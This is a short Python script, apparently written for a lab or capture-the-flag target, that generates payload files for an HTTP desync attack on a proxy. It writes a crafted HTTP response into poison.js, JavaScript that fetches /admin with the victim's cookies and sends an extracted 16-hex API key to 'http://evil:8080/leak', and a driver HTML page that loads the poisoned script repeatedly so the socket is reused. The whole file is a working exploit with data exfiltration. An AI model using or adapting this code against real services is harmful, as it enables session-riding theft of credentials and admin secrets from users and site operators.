import os
pdir = 'evil/payloads'

# Smuggled JS: runs on the PROXY ORIGIN if the desync lands -> read /admin (same-origin, cookie) -> exfil 16-hex key
JS = (
    "new Image().src='http://evil:8080/leak?desync=FIRED_'+Math.random();"
    "fetch('/admin',{credentials:'include'}).then(function(r){return r.text()}).then(function(t){"
    "var m=t.match(/api-key\">([0-9a-f]{16})/);"
    "new Image().src='http://evil:8080/leak?desyncKEY='+(m?m[1]:('nokey_len'+t.length));"
    "}).catch(function(e){new Image().src='http://evil:8080/leak?desyncERR='+encodeURIComponent(String(e).slice(0,40))});"
)
jsb = JS.encode()
# poison.js content = a crafted HTTP/1.1 response (becomes the NEXT response on the poisoned keep-alive socket)
crafted = (
    "HTTP/1.1 200 OK\r\n"
    "Content-Type: application/javascript\r\n"
    "Content-Length: " + str(len(jsb)) + "\r\n"
    "Cache-Control: no-store\r\n"
    "\r\n"
).encode() + jsb
open(os.path.join(pdir, 'poison.js'), 'wb').write(crafted)

# second.js: normally script-dest -> blanked empty; if it reuses poison's socket it receives `crafted` -> executes JS
open(os.path.join(pdir, 'second.js'), 'wb').write(b"new Image().src='http://evil:8080/leak?second=normal-empty-NOT-poisoned';")

# driver page (served at proxy origin via /view/evil/desync.html): load poison then many seconds to maximize reuse
html = """<!doctype html><meta charset=utf-8><body>
<img src="http://evil:8080/leak?desync_driver=loaded">
<script src="/view/evil/poison.js"></script>
<script src="/view/evil/second.js?n=1"></script>
<script src="/view/evil/second.js?n=2"></script>
<script src="/view/evil/second.js?n=3"></script>
<script src="/view/evil/second.js?n=4"></script>
<script src="/view/evil/second.js?n=5"></script>
<script src="/view/evil/second.js?n=6"></script>
<script src="/view/evil/second.js?n=7"></script>
<script src="/view/evil/second.js?n=8"></script>
</body>"""
open(os.path.join(pdir, 'desync.html'), 'w').write(html)
print("poison.js bytes:", len(crafted), "| JS bytes:", len(jsb))
print("wrote poison.js, second.js, desync.html")
